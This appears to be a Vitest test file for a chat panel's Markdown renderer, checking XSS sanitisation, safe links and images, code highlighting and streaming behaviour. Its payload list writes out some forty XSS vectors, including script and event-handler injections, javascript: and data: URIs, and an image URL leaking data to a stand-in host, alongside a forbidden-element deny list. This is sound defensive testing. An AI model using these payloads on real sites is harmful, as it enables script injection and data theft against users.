import { render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, describe, expect, it, vi } from "vitest";
import { MessageBody } from "../MessageBody.js";
import { healPartialMarkdown } from "./heal-markdown.js";
import { tokenize } from "./highlight.js";
import { linkDestination, ownChatImageSrc, safeLinkHref } from "./safe-urls.js";

const ORIGIN = "http://panel.test";

/** Known ways to get script into a page through text, in Markdown and in HTML, plus tricks with addresses and entities. */
const XSS_PAYLOADS: ReadonlyArray<{ name: string; text: string; shows?: string }> = [
  { name: "script tag", text: "<script>window.__xss = 1</script>", shows: "<script>" },
  { name: "script with src", text: '<script src="https://evil.test/x.js"></script>', shows: "<script" },
  { name: "img onerror", text: '<img src=x onerror="window.__xss = 1">', shows: "onerror" },
  {
    name: "img onerror in markdown line",
    text: 'ok\n\n<img src="x" onerror=window.__xss=1>\n\nok',
    shows: "onerror",
  },
  { name: "svg onload", text: "<svg onload=window.__xss=1>", shows: "<svg" },
  { name: "svg with script", text: "<svg><script>window.__xss=1</script></svg>", shows: "<svg>" },
  { name: "iframe", text: '<iframe src="https://evil.test"></iframe>', shows: "<iframe" },
  {
    name: "iframe srcdoc",
    text: '<iframe srcdoc="<script>window.__xss=1</script>"></iframe>',
    shows: "srcdoc",
  },
  { name: "object and embed", text: '<object data="x.swf"></object><embed src="x.swf">', shows: "<object" },
  { name: "link tag", text: '<link rel="stylesheet" href="https://evil.test/a.css">', shows: "<link" },
  {
    name: "style with an external address",
    text: "<style>body{background:url(https://evil.test/a.png)}</style>",
    shows: "<style>",
  },
  {
    name: "meta refresh",
    text: '<meta http-equiv="refresh" content="0;url=https://evil.test">',
    shows: "<meta",
  },
  { name: "form", text: '<form action="https://evil.test"><button>Go</button></form>', shows: "<form" },
  { name: "details ontoggle", text: "<details open ontoggle=window.__xss=1>x</details>", shows: "ontoggle" },
  { name: "html anchor javascript", text: '<a href="javascript:window.__xss=1">x</a>', shows: "javascript:" },
  { name: "markdown link javascript", text: "[x](javascript:window.__xss=1)" },
  { name: "markdown link mixed case", text: "[x](JaVaScRiPt:window.__xss=1)" },
  { name: "markdown link leading space", text: "[x](<  javascript:window.__xss=1>)" },
  { name: "markdown link entity scheme", text: "[x](java&#x73;cript:window.__xss=1)" },
  { name: "markdown link newline scheme", text: "[x](<java\nscript:window.__xss=1>)" },
  { name: "markdown link vbscript", text: "[x](vbscript:msgbox(1))" },
  {
    name: "markdown link data html",
    text: "[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
  },
  { name: "markdown link file", text: "[x](file:///etc/passwd)" },
  { name: "protocol relative", text: "[x](//evil.test/path)" },
  { name: "relative", text: "[x](/api/settings)" },
  { name: "autolink javascript", text: "<javascript:window.__xss=1>" },
  { name: "reference link javascript", text: "[x][1]\n\n[1]: javascript:window.__xss=1" },
  { name: "image javascript", text: "![x](javascript:window.__xss=1)" },
  { name: "image data svg", text: "![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)" },
  { name: "image external", text: "![tracker](https://evil.test/pixel.png)" },
  { name: "image external with query", text: "![](https://evil.test/p.png?leak=secret)" },
  { name: "image path outside the chat files", text: "![x](/api/settings)" },
  { name: "image protocol relative", text: "![x](//evil.test/p.png)" },
  { name: "entities", text: "&lt;script&gt;window.__xss=1&lt;/script&gt;", shows: "<script>" },
  { name: "entity encoded tag", text: "&#60;img src=x onerror=window.__xss=1&#62;", shows: "onerror" },
  { name: "math", text: "<math><mi xlink:href=javascript:window.__xss=1>x</mi></math>", shows: "<math>" },
  { name: "html comment tricks", text: "<!--><script>window.__xss=1</script>-->", shows: "script" },
  { name: "table with html", text: "| a |\n|---|\n| <img src=x onerror=window.__xss=1> |", shows: "onerror" },
  { name: "list with html", text: "- <script>window.__xss=1</script>\n- ok", shows: "<script>" },
  { name: "code fence is text", text: "```html\n<script>window.__xss=1</script>\n```", shows: "<script>" },
  { name: "base tag", text: '<base href="https://evil.test/">', shows: "<base" },
  { name: "template", text: "<template><script>window.__xss=1</script></template>", shows: "<template>" },
];

const FORBIDDEN_ELEMENTS =
  "script, iframe, object, embed, svg, math, style, link, meta, base, form, template, frame, frameset";

function expectSafe(container: HTMLElement) {
  expect(container.querySelector(FORBIDDEN_ELEMENTS)).toBeNull();
  for (const element of container.querySelectorAll("*")) {
    for (const attribute of element.getAttributeNames()) {
      expect(attribute.startsWith("on"), `${element.tagName} has ${attribute}`).toBe(false);
      const value = element.getAttribute(attribute) ?? "";
      if (attribute === "href" || attribute === "src" || attribute === "action" || attribute === "srcdoc") {
        expect(/^\s*(javascript|vbscript|data):/i.test(value.replace(/\s/g, ""))).toBe(false);
      }
    }
  }
  for (const link of container.querySelectorAll("a")) {
    expect(link.getAttribute("href")).toMatch(/^(https?:|mailto:)/);
    expect(link.getAttribute("target")).toBe("_blank");
    expect(link.getAttribute("rel")).toBe("noopener noreferrer");
  }
  for (const image of container.querySelectorAll("img")) {
    expect(image.getAttribute("src")).toMatch(/^\/api\/chat\/files\//);
  }
  expect((window as unknown as { __xss?: number }).__xss).toBeUndefined();
}

afterEach(() => {
  vi.restoreAllMocks();
});

describe("Markdown is drawn without raw HTML (AC-C-33)", () => {
  it.each(XSS_PAYLOADS)(
    "Given the payload '$name', Then nothing executes and nothing dangerous is in the page",
    (payload) => {
      const { container } = render(<MessageBody text={payload.text} />);
      expectSafe(container);
      if (payload.shows !== undefined) expect(container.textContent).toContain(payload.shows);
    },
  );

  it("Given every payload together in one answer, Then the page is still free of them", () => {
    const { container } = render(
      <MessageBody text={XSS_PAYLOADS.map((payload) => payload.text).join("\n\n")} />,
    );
    expectSafe(container);
  });

  it("Given the same payloads while the answer is still being written, Then they are just as safe", () => {
    const { container } = render(
      <MessageBody text={XSS_PAYLOADS.map((payload) => payload.text).join("\n\n")} streaming />,
    );
    expectSafe(container);
  });

  it("Given a text the owner typed with HTML in it, Then it shows as typed", () => {
    const { container } = render(
      <MessageBody text={'<img src=x onerror="window.__xss=1">'} markdown={false} />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("<img src=x");
  });
});

describe("links", () => {
  it("Given https, http and mailto links, Then each opens in a new tab with noopener and shows where it goes", () => {
    render(
      <MessageBody text="[site](https://example.org/a) [velho](http://example.net) [escreva](mailto:ana@example.org)" />,
    );
    const links = screen.getAllByRole("link");
    expect(links.map((link) => link.getAttribute("href"))).toEqual([
      "https://example.org/a",
      "http://example.net/",
      "mailto:ana@example.org",
    ]);
    for (const link of links) {
      expect(link).toHaveAttribute("target", "_blank");
      expect(link).toHaveAttribute("rel", "noopener noreferrer");
    }
    expect(screen.getByText("(example.org)")).toBeInTheDocument();
    expect(screen.getByText("(example.net)")).toBeInTheDocument();
    expect(screen.getByText("(ana@example.org)")).toBeInTheDocument();
  });

  it("Given a link with a forbidden scheme, Then its text stays and it is not a link", () => {
    render(<MessageBody text="[clique aqui](javascript:window.__xss=1)" />);
    expect(screen.queryByRole("link")).toBeNull();
    expect(screen.getByText("clique aqui")).toBeInTheDocument();
  });

  it("safeLinkHref and linkDestination read only the structure of an address", () => {
    expect(safeLinkHref("https://example.org/x")).toBe("https://example.org/x");
    expect(safeLinkHref("  https://example.org ")).toBe("https://example.org/");
    expect(safeLinkHref("ftp://example.org")).toBeNull();
    expect(safeLinkHref("//example.org")).toBeNull();
    expect(safeLinkHref("")).toBeNull();
    expect(linkDestination("https://sub.example.org:8080/x")).toBe("sub.example.org:8080");
    expect(linkDestination("not a url")).toBe("");
  });
});

describe("images", () => {
  it("Given an external image, Then it does not load and a marker takes its place", () => {
    const { container } = render(<MessageBody text="![gráfico](https://evil.test/p.png)" />);
    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByText("Imagem externa não carregada: gráfico")).toBeInTheDocument();
  });

  it("Given an image of the chat itself, Then it loads from the chat's files", () => {
    const { container } = render(<MessageBody text="![foto](/api/chat/files/f-1)" />);
    const image = container.querySelector("img");
    expect(image).toHaveAttribute("src", "/api/chat/files/f-1");
    expect(image).toHaveAttribute("alt", "foto");
  });

  it("ownChatImageSrc takes only a same-origin path under the chat's files", () => {
    expect(ownChatImageSrc("/api/chat/files/abc", ORIGIN)).toBe("/api/chat/files/abc");
    expect(ownChatImageSrc("/api/chat/files/wa%3Am1?inline=1", ORIGIN)).toBe(
      "/api/chat/files/wa%3Am1?inline=1",
    );
    expect(ownChatImageSrc(`${ORIGIN}/api/chat/files/abc`, ORIGIN)).toBe("/api/chat/files/abc");
    expect(ownChatImageSrc("https://evil.test/api/chat/files/abc", ORIGIN)).toBeNull();
    expect(ownChatImageSrc("/api/chat/files/", ORIGIN)).toBeNull();
    expect(ownChatImageSrc("/api/settings", ORIGIN)).toBeNull();
    expect(ownChatImageSrc("data:image/png;base64,AAAA", ORIGIN)).toBeNull();
  });
});

describe("structure of the answer", () => {
  it("Given a table, a task list and a quote, Then they are real elements", () => {
    const { container } = render(
      <MessageBody
        text={
          "| a | b |\n|---|---|\n| 1 | 2 |\n\n- [x] feito\n- [ ] falta\n\n> citação\n\n**forte** e *ênfase*"
        }
      />,
    );
    expect(container.querySelector("table")).not.toBeNull();
    const boxes = container.querySelectorAll('input[type="checkbox"]');
    expect(boxes).toHaveLength(2);
    expect(boxes[0]).toBeChecked();
    expect(boxes[0]).toBeDisabled();
    expect(boxes[1]).not.toBeChecked();
    expect(container.querySelector("blockquote")).not.toBeNull();
    expect(container.querySelector("strong")?.textContent).toBe("forte");
  });

  it("Given a wide table, Then it sits in a region that scrolls and the keyboard can reach", () => {
    render(<MessageBody text={"| a | b |\n|---|---|\n| 1 | 2 |"} />);
    const region = screen.getByRole("region", { name: /Tabela/ });
    expect(region).toHaveAttribute("tabindex", "0");
    expect(region.querySelector("table")).not.toBeNull();
  });

  it("Given headings, Then they are drawn small and keep a level that does not break the page outline", () => {
    render(<MessageBody text={"# Grande\n\n## Médio"} />);
    expect(screen.getAllByRole("heading", { level: 4 })).toHaveLength(2);
  });
});

describe("code blocks (AC-C-34)", () => {
  it("Given a fenced block with a language, Then it is highlighted and has a copy button that works", async () => {
    const user = userEvent.setup();
    const writeText = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue(undefined);
    const { container } = render(
      <MessageBody text={'```ts\nconst total = 42; // soma\nconst nome = "ana";\n```'} />,
    );
    expect(container.querySelector(".tok-keyword")?.textContent).toBe("const");
    expect(container.querySelector(".tok-number")?.textContent).toBe("42");
    expect(container.querySelector(".tok-comment")?.textContent).toBe("// soma");
    expect(container.querySelector(".tok-string")?.textContent).toBe('"ana"');
    await user.click(screen.getByRole("button", { name: "Copiar o código" }));
    expect(writeText).toHaveBeenCalledWith('const total = 42; // soma\nconst nome = "ana";');
    await waitFor(() =>
      expect(screen.getByRole("button", { name: "Copiar o código" })).toHaveTextContent("Copiado"),
    );
  });

  it("Given the clipboard refuses, Then the button says so", async () => {
    const user = userEvent.setup();
    vi.spyOn(navigator.clipboard, "writeText").mockRejectedValue(new Error("denied"));
    render(<MessageBody text={"```\nx\n```"} />);
    await user.click(screen.getByRole("button", { name: "Copiar o código" }));
    await waitFor(() =>
      expect(screen.getByRole("button", { name: "Copiar o código" })).toHaveTextContent(
        "Não foi possível copiar",
      ),
    );
  });

  it("Given inline code, Then it is not a block", () => {
    const { container } = render(<MessageBody text="use `npm test` aqui" />);
    expect(container.querySelector("figure")).toBeNull();
    expect(container.querySelector("code")?.textContent).toBe("npm test");
  });

  it("tokenize marks what it knows and leaves the rest alone, for any language name", () => {
    expect(tokenize("SELECT 1 -- um", "sql").map((token) => token.kind)).toEqual([
      "keyword",
      "plain",
      "number",
      "plain",
      "comment",
    ]);
    expect(
      tokenize('{"a": true, "b": 2}', "json")
        .filter((token) => token.kind !== "plain")
        .map((token) => token.text),
    ).toEqual(['"a"', "true", '"b"', "2"]);
    const unknown = tokenize("const x = 1", "klingon");
    expect(unknown.some((token) => token.kind === "keyword")).toBe(false);
    expect(unknown.some((token) => token.kind === "number")).toBe(true);
    expect(tokenize("x", null)).toEqual([{ kind: "plain", text: "x" }]);
    expect(tokenize("", "ts")).toEqual([]);
  });
});

describe("an answer still being written", () => {
  it("Given an open code block, Then it is drawn as a block and the rest of the text is not swallowed", () => {
    const { container, rerender } = render(<MessageBody text={"Veja:\n\n```py\nprint(1)"} streaming />);
    expect(container.querySelector("figure")).not.toBeNull();
    expect(container.textContent).toContain("Veja:");
    rerender(<MessageBody text={"Veja:\n\n```py\nprint(1)\n```\n\nPronto."} streaming />);
    expect(container.querySelectorAll("figure")).toHaveLength(1);
    expect(container.textContent).toContain("Pronto.");
  });

  it("Given an open bold run and open inline code, Then they are closed for the drawing", () => {
    const { container } = render(<MessageBody text="isto é **muito" streaming />);
    expect(container.querySelector("strong")?.textContent).toBe("muito");
    const code = render(<MessageBody text="rode `npm" streaming />);
    expect(code.container.querySelector("code")?.textContent).toBe("npm");
  });

  it("Given a list bullet with an asterisk, Then it is not taken for an open bold run", () => {
    expect(healPartialMarkdown("* um\n* dois")).toBe("* um\n* dois");
    expect(healPartialMarkdown("")).toBe("");
    expect(healPartialMarkdown("texto **ok**")).toBe("texto **ok**");
    expect(healPartialMarkdown("```\ncode")).toBe("```\ncode\n```");
    expect(healPartialMarkdown("~~~\ncode\n~~~")).toBe("~~~\ncode\n~~~");
  });

  it("Given the same text drawn again, Then the elements stay the same (no flicker)", () => {
    const { container, rerender } = render(<MessageBody text="Olá **mundo**" streaming />);
    const strong = container.querySelector("strong");
    rerender(<MessageBody text="Olá **mundo**" streaming />);
    expect(container.querySelector("strong")).toBe(strong);
  });
});
